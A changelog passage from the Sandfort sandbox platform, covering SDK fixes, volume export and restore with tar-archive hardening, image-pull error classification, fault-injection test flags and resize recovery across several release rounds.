  (`sdk/typescript/src/{stream-failure,transport,contexts,audit-export,sandbox-ops}.ts`;
  tests `tests/stream-failure.test.ts` incl. the end-to-end Node 20 shape, 609 in total;
  this commit; the hash is recorded in the next round)
- **fix(toolbox): honest kernel-state message for an inconclusive probe of a stuck cell.**
  A probe that times out, returns an unexpected exit code or raises `DriverError` (outcome `unknown`)
  no longer claims "was interrupted"; `stderr` ends with the new message `UNCONFIRMED_MESSAGE`
  ("the kernel state could not be confirmed, so the context was kept"). The outcome `alive` keeps
  the existing message, the context is kept in both cases. The strict-xfail test from 8bbf689 now passes.
  (`src/sandfort/toolbox/code_contexts.py`; tests r34/r35 updated in the same commit;
  this commit; the hash is recorded in the next round)
- **fix(audit): `quota.updated` rows carry the request id, IP and user agent.** `QuotaService` in
  wiring now gets `CorrelatedAuditRecorder` (like key events since 9571d1a), so
  `PUT /v1/org/quota` writes all three fields; a quota release outside a request (auto-stop,
  reconciler) still writes `null`, because there is no request. `docs/governance.md` no longer lists
  `quota.updated` as an exception. (`src/sandfort/api/wiring.py`; test in `tests/test_quota.py`;
  this commit; the hash is recorded in the next round)
- **feat(deploy): `partner-package.sh` assembles the partner delivery from a signed release dir.**
  It verifies the existing `SHA256SUMS(.sig)`, copies additional files (e.g. the spec export), extends
  and re-signs the manifest with the same key/namespace, self-verifies and creates
  `<dir>-<partner>.zip` with a hash for the delivery message — replaces the manual steps done per
  delivery (4× in round 75). (`deploy/partner-package.sh`; smoke tests with and without additional
  files; this commit; the hash is recorded in the next round)
- **docs(onboarding): one-page quickstart for the hosted beta.**
  `marketing/pilot/beta-quickstart.md` (delivery verification, installation, first sandbox;
  a summary of the connect guide, the guide remains the authority) is published as `quickstart.html` on
  the docs site, with an entry in the navigation and in the sitemap; the top of the connect guide points to it.
  `deploy/redeploy-beta.sh` ships the new key in the `sandfort-docs` ConfigMap.
  (`scripts/build_docs_site.py`, `scripts/docs_theme.py`, `tests/test_docs_site_build.py`;
  this commit; the hash is recorded in the next round)

#### Round 74 (after tag v0.1.0-beta.79; TypeScript SDK 0.1.1, design partner findings TS-001/TS-002/TS-004)
- **fix(sdk-ts): the `Sandbox` handle no longer loses seven response fields (TS-001).** The constructor
  of the `Sandbox` class did not assign `createdAt`, `updatedAt`, `stoppedAt`, `stopCause`,
  `isolation`, `volumes` and `egressAllowlist`, which `models.ts` already parses, so through create,
  get, list, update, reset and resize they were `undefined` and did not exist in the handle declaration.
  They are now assigned and declared. (`sdk/typescript/src/sandbox.ts`)
- **fix(sdk-ts): org facades honor per-call resilience options (TS-002).** `webhooks`,
  `apiKeys`, `audit.list`, `audit.verifyChain`, `usage` and `audit.exportLines` passed only
  `signal` to the transport, so the per-call `timeoutMs`, `deadlineMs` and `retries` were silently
  ignored (the README promised them). Now everything goes through `callArgs`. `ExportRequest` no longer
  redefines `timeoutMs` as a lower bound: an explicit `timeoutMs` limits the whole stream, as
  everywhere. (`sdk/typescript/src/{webhooks,api-keys,audit,usage,audit-export}.ts`)
- **fix(sdk-ts): request id from the `X-Request-ID` header when the error envelope has no `request_id`
  (TS-004).** `replyError` now falls back to the response header; the envelope id still takes
  precedence. (`sdk/typescript/src/reply.ts`)
- The package version `@sandfort/sdk` was raised to `0.1.1`; the README was aligned with `engines`
  (`node >=20.3`). Regression tests for the findings: `sdk/typescript/tests/phase1-findings.test.ts`
  (16 tests; 583 in total). The findings are from the offline package-contract check by Design Partner 1
  on the signed tarball, 2026-11-16; the server was not changed. (aa7579c1)

#### Round 73 (after tag v0.1.0-beta.77; SF78-001)
- **fix(volumes): orphaned `sf-vxfer` helpers of interrupted transfers no longer block recovery
  of the volume.** A restore killed in the middle of extraction (SIGKILL) leaves a helper container
  (`sf-vxfer-<hex>`, state Created, never started) that references the volume, so recovery at
  startup (`recover_interrupted_restores` → `clear_volume`), the "repair" restore and deletion of the volume
  after a killed export got 409 (volume is in use) until the helper is removed manually.
  Now `clear_volume`, `restore_volume` and `DockerDriver.remove_volume` remove, before working on the volume,
  every helper that mounts it (`volume_helper.remove_orphan_helpers`, without an age
  condition; every removal is logged at WARNING; never raises). The helper is never started, so
  state and age do not distinguish a live transfer from a dead one: transfers in progress are tracked by a
  (client, volume) in-process counter (`helper_container` increments it before anything that is created
  on the daemon and decrements it in `finally`), so helpers of transfers in progress are never cleaned (deletion
  during a live export still gives 409). The 6 h prune also skips volumes with a transfer in
  progress, so a long (>6 h) live export is not harmed by a concurrent transfer. Limitation: the counter
  sees only its own process, so one API process per host with volumes applies (another process on the
  same daemon could lose live transfers; `docs/operations.md`).
  (`src/sandfort/drivers/docker/volume_helper.py`,
  `src/sandfort/drivers/docker/volume_transfer.py`, `src/sandfort/drivers/docker/driver.py`,
  `docs/operations.md`, `tests/test_volume_orphan_helper_r73.py`; this commit)

#### Round 72 (after tag v0.1.0-beta.77; test hooks for the agreed fault window)
- **Two new fault-injection flags** (`SANDFORT_FAULT_INJECTION`; both are automatically shown
  in the `GET /v1/status` notice through the existing `fault_notice`, which gives the partner independent proof
  that they are active): `restore_extract_hold` freezes the restore upload in the Docker driver only after the
  first assembled part of the tar has been handed to the daemon (works for small archives too, before the end of the body), so a kill
  of the process is guaranteed to land after extraction has started; a cancelled request still cleans up properly
  (the existing cleanup). `volume_recovery_clear_fail` makes recovery at startup not empty
  any marked volume (the driver is not even called, markers remain, no audit records), which
  tests the 409 `restore_unrecovered` branch for export and mounting and recovery by a new
  restore; in-request paths are untouched. Both flags do nothing when they are not set.
  (`src/sandfort/config.py`, `src/sandfort/drivers/docker/volume_transfer.py`,
  `src/sandfort/services/volume_restore_recovery.py`, `tests/test_fault_flags_r72.py`;
  this commit)

#### Round 71 (after tag v0.1.0-beta.76)
- **Restore recovery after a process crash: after recovery the volume is empty or complete,
  never partial.** Restore now writes a persistent marker `volumes.restoring_since` (migration
  `0025`) after the first decompressed chunk and before the driver empties the volume and starts
  extraction; the marker is cleared on success and in the existing shielded cleanup (only if the
  emptying succeeded — a volume that could not be emptied keeps the marker). At API process
  start (roles `api` and `all`, before the first request; not `worker`) every volume with a
  dangling marker is emptied through the driver `clear_volume`, the marker is removed and an audit
  record is written (`volume.restore`, outcome error, actor `system`, `details.reason` `recovered_after_crash`,
  `details.volume_emptied`); a `DriverError` leaves the marker for the next start, a vanished provider
  volume only has its marker removed. While a volume carries a dangling marker, export and mounting into a new
  sandbox are refused with 409 `CONFLICT`, `details.reason` `restore_unrecovered`; a new restore of the same
  volume remains allowed (it replaces the content and marks again). Recovery clears the marker with a
  compare-and-clear query (`UPDATE ... WHERE restoring_since = :observed`), so it never deletes the
  marker of a newer restore. Limits: the marker does not record the process — one API process per host with
  volumes (documented); an interruption BEFORE the first decompressed chunk still leaves the old
  content untouched (no marker is written). Covers a finding from the audit partner's fault window
  2026-11-14 (a post-extraction hard kill could leave partial content).
  (`src/sandfort/services/volume_transfer.py`, `src/sandfort/services/volume_restore_recovery.py`,
  `src/sandfort/api/app.py`, `tests/test_volume_restore_marker_r71.py`; this commit)

#### Round 70 (after tag v0.1.0-beta.76; operational edge fix, no code change)
- **Public API edge: pre-body 413 and visibility of the transfer limit (INCONCLUSIVE pair from
  beta.74):** the live ingress `api.sandfort.dev` did not have `proxy-request-buffering: "off"`, so
  nginx waited for the whole body before passing even the headers to the server. A request with `Content-Length`
  above the server limit but below the edge backstop (256 MiB + 1, below `proxy-body-size:
  512m`) hung without any response (measured: 12 s until the client timeout), even though the server
  refuses before the body (`api/routes/volumes.py` `_refuse_declared_oversize`, fs `MAX_UPLOAD_BYTES`).
  The same buffering serialized parallel restores at the edge, so the transfer slots
  (`services/transfer_slots.py`, 2 per org / 8 per process) did not overlap on the server side and the limit
  could not be observed from outside. The annotation was added to the live edge on 2026-11-14; the same probe
  now gets a server response in ~0.2 s. The runbook (`.context/deployment.md` §API edge body limit)
  now lists three required settings and records the live state; the example `deploy/k8s/ingress.yaml`
  (which already has the annotation) got a comment on why it is load-bearing. Server code and spec
  unchanged; the server was not restarted.

#### Round 69 (fix after the beta.75 retest)
- **SF75-001, network phrases in the body of a 401/403 response:** a registry that RESPONDED with 401/403 with a
  body that mentions network words (`unauthorized: dial tcp: lookup backend.invalid: no such
  host`) returned a retryable `registry_unreachable`, because the "hard transport wins" guard
  scanned the whole text. Now transport is looked for only in the daemon's own words BEFORE the registry echo
  (`unauthorized:` / `denied:`): the response body is registry data and keeps
  `image_access_denied`, while a token fetch that could not dial is still
  `registry_unreachable` (`src/sandfort/drivers/docker/images.py`,
  `tests/test_pull_body_network_text_r69.py`; two earlier tests that encoded the old rule
  were rewritten so that transport is in the daemon prefix). The documented precedence in
  operations and the guide has been extended with the same rule.

#### Round 68 (fixes after tag `v0.1.0-beta.74`)
- **SF74-001, duplicates in the restore archive:** `duplicate_entry` is now raised for EVERY later member
  whose normalized path equals the path of an earlier member (file, directory and symlink, in any
  combination; `./a` and `a` are the same path), not only for a member on the path of an earlier
  symlink. Two regular files with the same name no longer return 200 with the second overwriting the
  first: 422 `forbidden_entry` with `details.violation` `duplicate_entry`, the existing contract empties the volume
  (`details.volume_emptied` `true`). The set of seen paths is bounded by
  `MAX_MEMBERS`. Change: `src/sandfort/drivers/docker/tar_policy.py`; tests:
  `tests/test_tar_duplicates_r68.py`.
- **SF74-002, answered 401/403 with TLS text in the body:** `unauthorized: x509: certificate has
  expired` (401) returned `registry_tls_error`, and `denied: x509: certificate has expired` (403)
  `image_not_found`. Cause of 401: the registry body arrives after the error code, so only the weak marker
  `unauthorized: ` (checked AFTER the TLS check) saw the refusal. Cause of 403: moby wraps every
  registry `DENIED` response in the sentence "pull access denied for ..., repository does
  not exist or may require 'docker login': denied: <message>", and `clean_message` replaces it with
  the phrase `the image could not be pulled`; the not-found family branch was decided first and never
  read the registry body. Fix in `src/sandfort/drivers/docker/images.py`: (1) a sentence followed
  by `denied: <message>` that is not the standard Docker Hub message ("requested access to the resource
  is denied") nor GHCR's bare `denied` is no longer not-found (standard repos stay
  `image_not_found`, so a private and a nonexistent Hub repository are still indistinguishable); (2)
  the registry `unauthorized: <message>` / `denied: <message>` (as the whole text, at the start of a line
  or after a colon) is `image_access_denied` before the TLS, throttle and 5xx checks, except when the text
  shows a hard transport failure (dial, lookup, timeout, refused, EOF). A real TLS failure
  (x509 in the handshake, HTTPS-to-HTTP) stays `registry_tls_error`. The order is described in
  `docs/operations.md` and the guide; tests: `tests/test_pull_denial_precedence_r68.py`.
- **SF74-003, OpenAPI for volume transfer:** `GET /v1/volumes/{id}/export` in the spec returns 200
  `application/gzip` (binary) instead of `application/json`; `POST /v1/volumes/{id}/restore` has a
  required `requestBody` `application/gzip` (binary), 413 with the described causes and no 415
  (the body is not JSON). The declarations are in `src/sandfort/api/openapi_volumes.py`; the spec was re-exported;
  tests: `tests/test_openapi_volume_transfer_r68.py`.
- **SF74-004, two phases of restore:** the guide and `docs/operations.md` now distinguish a refusal before the
  start of extraction (volume untouched, no `volume_emptied` key; this includes a gzip error
  visible in the first decoded block, up to 1 MiB, for example a bad CRC in a small archive) from a failure after the
  start (volume empty, `volume_emptied` `true`; bad CRC in a larger archive, tar-level refusals,
  duplicates). The early refusal is intentionally kept; API behavior was not changed, because
  `volume_emptied: false` already means "emptying did not succeed" and must not be overloaded. Tests:
  `tests/test_volume_restore_phases_r68.py`.

#### Round 67
- **Signed self-host bundle for a design partner without repo access:** the new
  `deploy/release-bundle.sh <tag> <wheels-dir> [out-dir]` builds `sandfort-selfhost-<tag>.tar.gz` from the
  output of `deploy/release-wheels.sh`. Contents: three wheels, `SHA256SUMS` + `SHA256SUMS.sig`,
  `release-allowed-signers`, `RELEASE.txt` (extended with the recipe for the bundle), `deploy/host-setup.sh`,
  `deploy/node-setup.sh`, `deploy/seccomp.json`, `deploy/selfhost/{Dockerfile,compose.yml,
  sandfort.env.example}` and `INSTALL.md`. The script writes `BUNDLE-SHA256SUMS` over all other
  files and signs it with the same key (`SANDFORT_RELEASE_KEY`), principal
  `release@sandfort.dev` and namespace `sandfort-release`, so the partner verifies one signature for the
  whole bundle. Before packaging it checks the wheel signature, that the `HEAD` commit is the one from `RELEASE.txt` and
  that `deploy/` is clean (`SANDFORT_BUNDLE_UNSAFE=1` skips those two checks, for tests only); after
  packaging it unpacks the tarball and verifies the signature and sums again.
- **`deploy/selfhost/`:** the `Dockerfile` installs the SERVER WHEEL from the bundle root
  (`COPY sandfort-[0-9]*.whl`, no source build, user uid 10001, the same `EXPOSE` and
  `sandfort-server` as `deploy/Dockerfile`; migrations go through `python -m sandfort.admin_cli
  migrate`, because `alembic.ini` is not in the bundle and the migrations are in the wheel). `compose.yml` is adapted
  from `compose.prod.yml` (API + Postgres 16, Docker socket, seccomp mounted from the bundle, optional
  notice mount, the build context is the bundle root). `sandfort.env.example` has every required
  `SANDFORT_` variable with a comment and empty secrets. Deviation: compose reads
  `sandfort.env` (a copy of the example), not the example itself, so the example stays as it was signed.
- **`deploy/selfhost/INSTALL.md`:** host requirements as on the beta (Ubuntu 24.04, Docker Engine,
  `/var/lib/docker` on XFS with `pquota`, overlay2, gVisor, optional Kata, Postgres 16), bundle verification
  (`ssh-keygen -Y verify -n sandfort-release`), `node-setup.sh --check`, compose, migrate and
  bootstrap, smoke test, upgrade and rollback, the chapter "Snapshot recovery through a registry"
  (export, `docker load`, tag, push, register by digest, hash comparison) and the sequence for a
  disabled webhook endpoint (PATCH `enabled=true` resets the counter, then redeliver; redeliver on a
  disabled endpoint is 409).
- Documentation: `docs/release.md` describes the bundle; `marketing/pilot/partner-install-guide.md`
  no longer assumes a checkout (wheels instead of `pip install -e`) and points to the bundle for the
  soak. `pyyaml` was added to the `dev` dependencies (a test parses compose). The spec was not regenerated, the API does not
  change. Tests: `tests/test_release_bundle_r67.py` (no Docker, a fake wheels directory and an
  ed25519 key from tmp).
- **Volume export and restore (design partner request):** `GET /v1/volumes/{id}/export` (scope
  `volumes:read`) returns the files of the volume as a gzip tar (`application/gzip`, `Content-Disposition`
  `<name>.tar.gz`), and `POST /v1/volumes/{id}/restore` (scope `volumes:write`) replaces the content of the volume
  from a gzip tar sent as the request body (at most 256 MiB compressed). Both are audited as
  `volume.export` (row before the first byte, name only) and `volume.restore` (bytes or failure reason and
  `volume_emptied`). The Docker driver reads and writes through a helper container that is only created, never
  started (network `none`, `cap_drop=ALL`, `no-new-privileges`, volume at `/volume-data`, `ro,nocopy`
  for export and `rw,nocopy` for restore, always force-removed; leftover helpers older than 6 h are removed
  by the label `sandfort.volume_transfer`); the files are copied by the Docker daemon (`get_archive`/`put_archive`).
  A volume that was not created by the platform (without the label `sandfort.managed`) is never mounted.
  The protocol `VolumeTransferDriver` (`export_volume`, `restore_volume`, `clear_volume`) is implemented by
  `DockerDriver` and `FakeDriver`; another driver answers 409 `CONFLICT` with `reason` `unsupported_mode`.
- **Restore semantics (headline): empties first, then unpacks, not atomic.** The volume is emptied
  (removed and created again with the same name, driver, options and labels), then the archive is unpacked;
  every failure after the start leaves the volume EMPTY and the response says so (`details.volume_emptied`):
  an invalid, interrupted or oversized tar, a refused member, a dropped connection. A body that is not gzip, is empty
  or has no data is refused with 422 before emptying (volume untouched). 409 `in_use` while any
  sandbox that is not deleted mounts the volume, 409 `restore_in_progress` for a second restore in the same
  process. Quotas: compressed body up to 256 MiB (413 before reading the body for a larger `Content-Length`),
  decompressed bytes are counted and must fit in `SANDFORT_VOLUME_MAX_BYTES` when set (413,
  volume empty); the org quota is NOT checked. Known race: a sandbox created right after the
  mount check can mount the volume in the middle of a restore.
- **Archive policy on restore (`drivers/docker/tar_policy.py`):** regular files, directories
  and symbolic links with a relative target inside the volume are allowed; mode (including setuid, setgid
  and sticky, safe because every sandbox runs with `no-new-privileges`), uid, gid and time are kept as
  written, extended attributes are not. The server builds a NEW tar from the approved headers. Everything else is 422
  `UNPROCESSABLE` with `details.reason` `forbidden_entry`, `details.violation` (`path_traversal`,
  `absolute_path`, `invalid_name`, `invalid_link_target`, `hardlink`, `symlink_absolute`, `symlink_escape`,
  `symlink_through`, `duplicate_entry`, `special_file`, `unsupported_entry`, `header_too_large`,
  `too_many_entries`), `details.entry` and `volume_emptied`.
  Limitation of the round: export is a faithful read without policy, so a volume with an absolute symbolic link
  (e.g. `bin/python -> /usr/bin/python3` in a venv) or a hard link exports successfully, but restoring that
  archive is refused with a 422 that names the member. `FakeDriver` now REFUSES forbidden members (same
  policy) instead of silently dropping them. Export has no checksum: a truncated body cannot be
  recognized by the client without `gzip -t`; exporting a volume that a sandbox is still writing is not a point-in-time snapshot.
- **Hardening after the security review (same round):** (1) pax/GNU headers larger than 1 MiB
  (`MAX_EXTENDED_HEADER_BYTES`) are refused after reading about 1 MiB (`header_too_large`; `tarfile` would
  hold them entirely in memory: a 400 MiB header consumed 888 MiB), the limit applies to every individual
  read of the parsed stream, so even the pax `size` does not bypass it. (2) A control character (and NUL) in a name or link target
  is refused (`invalid_name`, `invalid_link_target`; targets longer than 4096 bytes too), every
  rebuilt header is parsed back and the name, target and type must be identical to the checked ones (the daemon
  reads C strings, so a NUL in `linkpath` must not create a link that escapes); user and group names are
  not carried over. (3) Decompression is always limited to 64 times the compressed size (`EXPANSION_RATIO`,
  never below 16 MiB, `EXPANSION_FLOOR_BYTES`; the basis is `Content-Length` or the bytes received so far)
  in addition to `SANDFORT_VOLUME_MAX_BYTES`: 413 with `details.max_expansion_ratio`, volume empty; previously, without
  the limit, a 256 MiB gzip of zeros would write about 256 GiB. (4) At most 100000 members per archive
  (`too_many_entries`; this also bounds the set of symbolic links). (5) Concurrent transfers:
  `SANDFORT_MAX_VOLUME_TRANSFERS_PER_ORG` (2) and `SANDFORT_MAX_VOLUME_TRANSFERS` (8), 0 = no limit;
  export holds the slot until the stream is closed, restore for its duration; over the limit 409 `CONFLICT` with
  `reason` `org_transfer_limit` or `transfer_limit` (`services/transfer_slots.py`). (6) Cleanup of
  leftover helper containers removes only a container with the name `sf-vxfer-*`, without the `sandfort.sandbox_id` and
  `sandfort.managed` labels and with a readable old timestamp (a label from a sandbox image is not enough).
  (7) At most 1000 gzip members in the body (`MAX_GZIP_MEMBERS`; more is 422): a flood of empty 20-byte
  members consumes CPU without output that the ratio would limit; decompression yields to the event loop
  per received chunk (`anyio.lowlevel.checkpoint`).
  Tests: `tests/test_tar_policy_hardening_r67.py`, `tests/test_volume_transfer_limits_r67.py` and additions to
  `tests/test_docker_volume_transfer_r67.py`.
- **Python SDK and CLI:** `client.volumes.export(volume_id, path)` (streams to a file, deletes the
  partial file on failure, returns the bytes) and `client.volumes.restore(volume_id, source)` (path, bytes or
  binary file object; larger than 256 MiB is refused locally; the body is never sent again after a
  dropped connection; returns `VolumeRestore`), sync and async; `sandfort volume export <id|name> -o <file>` and
  `sandfort volume restore <id|name> <file>`, `--json` as with `snapshot export`. The helper functions for
  writing the stream are in `_download.py` (shared with snapshot export). The TypeScript SDK remains a subset without this.
  Along the way: `upload_limit_error` and `MIB` were moved to `sandfort.errors` for `lint-imports`
  (`toolbox.fs_range` re-exports them).
- **Documentation** (this commit; the hash is recorded in the next round): `docs/operations.md` (section "Volume export and restore": table of semantics and
  policy with sources, examples), the guide (section in "Volumes"), the operation description in OpenAPI; the spec and
  `site/docs` regenerated. Tests: `tests/test_volume_transfer_r67.py`, `tests/test_tar_policy_r67.py`,
  `tests/test_volume_restore_policy_r67.py`, `tests/test_docker_volume_transfer_unit_r67.py`,
  `tests/test_docker_volume_clear_unit_r67.py`, `tests/test_docker_volume_transfer_r67.py` (docker),
  `tests/test_sdk_volume_transfer_r67.py`, `tests/test_cli_volume_transfer_r67.py`.
- **Error taxonomy on image pull (design partner request):** HTTP 429 (Docker Hub
  "toomanyrequests: You have reached your pull rate limit") and HTTP 5xx ("received unexpected HTTP
  status: 503 Service Unavailable", containerd "unexpected status from ... request to ...: 503")
  become `registry_unreachable` (retry after a pause), instead of `start_failed`. A TLS validation error
  (`x509:`, "certificate", "http response to https client") gets the new code
  `registry_tls_error`, which is NOT retried: the fix is trust or registry configuration, not the
  network (previously it went to `registry_unreachable` with the instruction "retry after a pause"). The new type
  `DriverRegistryTlsError` is a direct descendant of `DriverError`, intentionally not `DriverRegistryUnreachable`,
  so a loop that catches "unreachable" does not retry the TLS error. `error_reason` is a fixed sentence
  built only from the reference; daemon text goes only to the `debug` log. "EOF" and "TLS handshake
  timeout" remain `registry_unreachable` (network condition, not validation). The order in
  `classify_known_pull_failure`: not-found family and the sentence about a refused pull, then
  unparsable reference, then registry response 401/403 (wins over TLS, 429/5xx and transport), then TLS
  validation, then 429/5xx and transport, then anchored refusal phrases, then weak network markers. The markers
  are anchored (never bare words, because the daemon echoes text chosen by the tenant): "certificate" only
  as a whole word outside the path, host and tag, "x509:" only as the Go sentence "x509: <sentence>",
  "toomanyrequests:" only as a docker code, and the containerd status only immediately after the request URL. The same
  TLS class also covers "tls: first record does not look like a TLS handshake" (plain-HTTP registry).
  A CPU architecture mismatch comes out as `image_not_found`: Docker picks the platform from the manifest
  list and reports not-found when none matches, and the marker "no matching manifest" classifies that
  regardless of HTTP status (actual text from Docker Engine 29.8.2, 2026-11-13, covered by a test);
  that is Sandfort's mapping of the daemon response, not a registry response.
  `ERROR_CODES`, `IMAGE_PULL_ERROR_CODES`, the SDK `ErrorCode` and `ERROR_CODE_REGISTRY_TLS_ERROR`
  (parity is covered by a test), the `error_code` description in the OpenAPI spec (regenerated),
  `docs/operations.md`, the integration guide and the SDK README were updated. The TypeScript SDK does not carry the
  code list. Tests: `tests/test_pull_taxonomy_r67.py`.

#### Round 66
- **Resize keeps the root file system files (S1, reported by the first external design partner):**
  `POST /v1/sandboxes/{id}/resize` deleted all files from the root file system on all
  isolation tiers, because the start after resize created a new container from the original image
  (`/tmp/m` and `/root/m` disappeared after stop, resize, start; a plain stop/start kept them).
  Now the start after resize commits the stopped container to a temporary local image
  `sf-resize-<id malim slovima>`, creates a new container (same hardening, labels, volumes, new
  resources, disk quota) from that image and removes the image, also when creation fails (best effort, `debug`
  log). The image carries the label `sandfort.resize_image`; a container created from it inherits it, so the
  Docker driver on `destroy` also removes the image that remained as its base (only if it has
  no name, so a snapshot committed from such a container is never a target). Works on runc, runsc and
  kata, because commit works on every stopped container. A failed commit leaves the old
  container untouched. `reset` was not changed and still deletes everything. Protocols:
  `commit_container(..., labels=)` and `remove_image(..., force=)`. Note: what was written before
  resize becomes part of the image the new container starts from, so it does not count toward the `disk_gib` of its
  writable layer. Tests: `tests/test_resize_keeps_files_r66.py`,
  `tests/test_docker_resize_image_unit_r66.py`, `tests/test_docker_resize_r66.py` (docker).
  Documentation: guide (resize section and OOM tip), operation description in OpenAPI,
  `docs/isolation-tiers.md`; spec and `site/docs` regenerated.
- **A second resize of the same sandbox works (regression of the first S1 fix, found by a partner on the beta):**
  the first fix force-removed the image `sf-resize-<id>` right after a successful `create`, even though the
  newly created (not started) container still referenced it. On classic overlay2, `rmi -f` of an image
  referenced only by stopped containers DELETES the image record (Docker Desktop with the containerd
  store only removes the tag, so the local docker test did not see the error), so the commit of the next
  resize found `No such image: sha256:...` and `POST /start` returned 404. Now: (1) the tag
  `sf-resize-<id>` stays while the sandbox lives; the next resize commits to the same tag, and after a successful
  `create` it removes the PREVIOUS image by id on a best-effort basis if it differs (`debug` log); a failed
  `create` still removes the newly made commit; (2) the Docker driver on `destroy` (with
  `remove_volumes`, i.e. the end of the sandbox, not a container replacement during resize) after removing
  the container also force-removes the tag `sf-resize-<id>` (also after a reset, when the container no longer has
  the marker); (3) a failure of the commit/container replacement at start is `500 INTERNAL` with the message "resize
  could not prepare the sandbox's container; try again or contact the operator", the cause stays in
  the server log, never again 404 for a sandbox that exists (the row is untouched, the start can be repeated as soon as
  the cause goes away); `DriverUnsupported` stays 501. (4) `FakeDriver` models overlay2
  (`overlay2_images=True` by default): force-removing an image used only by stopped
  containers DELETES the image, so a later commit of such a container raises the same "No such image";
  `overlay2_images=False` is the containerd mode. Tests: second and third resize, destroy deletes the tag,
  failed commit then repeated start, fake model in `tests/test_resize_keeps_files_r66.py`, unit
  tests of tag removal in `tests/test_docker_resize_image_unit_r66.py`, docker test with a tag
  that exists while the sandbox lives and disappears after deletion in `tests/test_docker_resize_r66.py`.
  Guide: the hosted beta CAN set limits per org (partners now have them), `null` means
  unlimited (it used to say all limits are `null`); `site/docs` regenerated.
- **Recovery after an interruption in the middle of a container replacement + a controlled hook for fault injection
  (agreed fault-injection test with the design partner):** (1) when `create` after `destroy` fails,
  the temporary image `sf-resize-<id>` is no longer removed (the only copy of the sandbox files), a
  `warning` is logged that the data lives in the image until the next successful start; a failed `destroy` still removes
  the fresh commit because the old container is alive. (2) `_recreate_if_resized`: when the container does not exist
  (`DriverNotFound` on inspect), and the image `sf-resize-<id>` exists (`image_exists` from
  `ImageRegistryDriver`, already in the protocol, fake and docker driver), start creates a container from that image
  with the row's current resources and writes a new `driver_ref`, so a repeated start after an interruption really
  works; without the image the old behavior remains (start itself reports the missing container). (3) The new
  setting `fault_injection` (`SANDFORT_FAULT_INJECTION`, comma-separated, by default
  empty): `resize_commit_fail` raises `DriverError` instead of the commit (nothing is touched),
  `resize_create_fail` instead of `create` after the commit and destroy; both give the existing
  `500 INTERNAL`. An unknown name is a load-time error. Safeguards: a warning in the log at start,
  `GET /v1/status` `notice.message` carries `fault injection active: <vrednosti>` and without
  `status_notice_file` (appended to the file text), `doctor` has a row `fault injection` that is
  `FAIL` while the setting is set. Documented in `docs/operations.md` (hook never in
  production). Tests: `tests/test_resize_fault_injection_r66.py`, modified
  `tests/test_resize_keeps_files_r66.py` (a failed create keeps the image), docker recovery case in
  `tests/test_docker_resize_r66.py`.
- **Webhook URL: a transient DNS failure is no longer "host does not resolve" (S2, first external partner):**
  `POST /v1/webhooks` with `https://example.com/audit` answered 422 after 5,17 s because the SSRF
  check reported resolver errors (timeout, SERVFAIL, `EAI_AGAIN`, other `OSError`) as permanent
  "does not resolve". Now resolver responses are separated: NXDOMAIN/NoData (`EAI_NONAME`,
  `EAI_NODATA`, empty response) stays 422 `UNPROCESSABLE` with `details.reason` `not_resolved`;
  a transient failure is retried once after 0,5 s, and a second failure answers 503 `DNS_UNAVAILABLE`
  (`details.reason` `dns_unavailable`, `Retry-After: 2`, message "could not verify the webhook host:
  DNS lookup failed; try again") and creates nothing. The same applies to `PATCH` with a new URL. A single
  lookup is limited to 2,5 s, so the check takes at most 5,5 s. The audit row of a rejected call carries
  `reason` (`not_resolved` / `dns_unavailable`); delivery classifies both as `dns`. Spec, guide,
  `docs/operations.md` (error table) and `docs/governance.md` updated.

#### Round 65: fs and drivers (lane c)
- **`HEAD /download` answers the same as `GET` (contract):** under `/proc`, `/sys` and `/dev` `HEAD` no longer
  answers from `stat` (200, or 416 `bytes */0` with `Range`), but queries the archive like `GET`, so the
  response is 404 when `GET` gives it. The error body of `HEAD` and `GET` for a nonexistent path is the same
  (`no such path`, `details.path`), so `Content-Length` is the same too.
- **OpenAPI (contract):** the description of `GET` and `HEAD` on `/download` lists 409 `CONFLICT` for a symlink; the description
  of `GET` states that `If-Range` is compared with a weak ETag, which deviates from RFC 9110 (kept because
  it enables resuming downloads); the same note in `sdk/python/README.md`.
- **Docker driver:** `.sf-exec-*.pid` and `.sf-pty-*.pid` from earlier runs remain in `/tmp` when
  stopping the sandbox kills the wrapper (a stopped container does not run exec), so
  `DockerDriver.start` removes them after start (detached, best effort, `debug` log when the container
  is gone).
- **`audit verify-head` / `verify_export`:** the line count is checked before the SHA-256 content, so
  removed or added rows give `count_mismatch`, and a modified or moved row (same count)
  gives `content_mismatch`. Previously the digest, which covers all lines, always gave `content_mismatch`
  and `count_mismatch` was unreachable. The reason text and documentation follow the new order.

#### Round 64 (after the tag `v0.1.0-beta.68`)
Items were committed to main after the tag `v0.1.0-beta.68`, by group: API and snapshots, toolbox
and driver, CLI and SDKs, deploy, documentation and site. Each is derived from the titles in
`git log v0.1.0-beta.68..HEAD`. Items the operator sees are marked with "(operator)", and changes
to the contract with "(contract)". Earlier short items about the same changes (shared volumes, 413 and `Range`) from
the round 62/63 section are merged here.

**Operator duties in this round (operator):**
- **Redeploy `api`** (24d602d, 66623ac): `deploy/redeploy-beta.sh api` applies two migrations,
  `0023` (`shared_volume_labels` on the API key) and `0024` (column `labels` on snapshots, server
  default `{}`). Both only add a column; existing rows get an empty set. The same redeploy ships 413 before
  the body, `Range` and `HEAD` on download and the new rules for snapshots below.
- **Redeploy `docs` and `landing`** (9f6dea7, 42f0c7f, a73e5d9): the CSP in `docs.conf` and `landing.conf`
  no longer lists font hosts (`fonts.googleapis.com`, `fonts.gstatic.com`); the pages use
  system fonts. The new releases page reads the current tag from git, and `/404` responds with status 404.
  The docs site is rebuilt (`scripts/build_docs_site.py`).

1) API and snapshots:
- **Upload over the limit** (4b3b4b0): rejected before reading the body with 413 and names the limit.
  Download accepts a single `Range`, and `HEAD` of the same path is in the spec (details in "Contract changes").
- **Labels on snapshots** (66623ac, e695718): `register` and creation from a sandbox accept
  `labels`, the list accepts a repeatable filter `label=k=v`, and a key restricted by labels gets its scope
  merged into the labels of every snapshot it creates. A snapshot with labels is visible to such a key
  when its labels contain the scope or when the source sandbox is in the scope. `snapshot.register` and
  `snapshot.create` carry the stored labels in the audit details.
- **Deleting a shared snapshot** (e695718): a key restricted by labels deletes a snapshot only if it
  reaches it through labels or through the source sandbox; registered and built snapshots without
  labels give 403.
- **Shared volume set** (55e85b4): a key with `shared_volume_labels` cannot create a volume
  whose labels contain all of its shared labels (403 `FORBIDDEN`). Before that, a single student
  key could place a volume next to the teacher's dataset. The name stays unique per
  org, so claiming the name still succeeds.
- **`labels` columns** (e695718): `SnapshotRow.labels` and `VolumeRow.labels` get the server default
